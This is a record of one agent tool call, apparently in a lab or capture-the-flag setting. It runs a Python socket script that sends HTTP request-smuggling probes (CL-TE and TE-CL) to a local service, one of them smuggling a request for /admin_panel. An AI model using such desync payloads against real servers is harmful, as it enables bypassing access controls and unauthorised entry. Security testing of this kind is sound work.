# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport socket\n\ndef send(name, data, wait=1.5):\n    s=socket.create_connection(('127.0.0.1',32862),timeout=5)\n    s.sendall(data)\n    s.settimeout(wait)\n    buf=b''\n    try:\n        while True:\n            c=s.recv(4096)\n            if not c: break\n            buf+=c\n    except socket.timeout: pass\n    s.close()\n    print('====',name,'len',len(buf))\n    print(buf[:600].decode(errors='replace'))\n    return buf\n\n# probe 1: CL-TE style - TE chunked + CL header, smuggled suffix\ndata=b'POST / HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nContent-Length: 6\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n0\\r\\n\\r\\nX'\nsend('CL-TE-front', data)\n\n# probe 2: TE-CL style\ndata=b'POST / HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nContent-Length: 6\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n0\\r\\n\\r\\nGET /admin_panel HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\n\\r\\n'\nsend('probe2', data)\nEOF"},"identifier":"hrs_probe_front"}
```

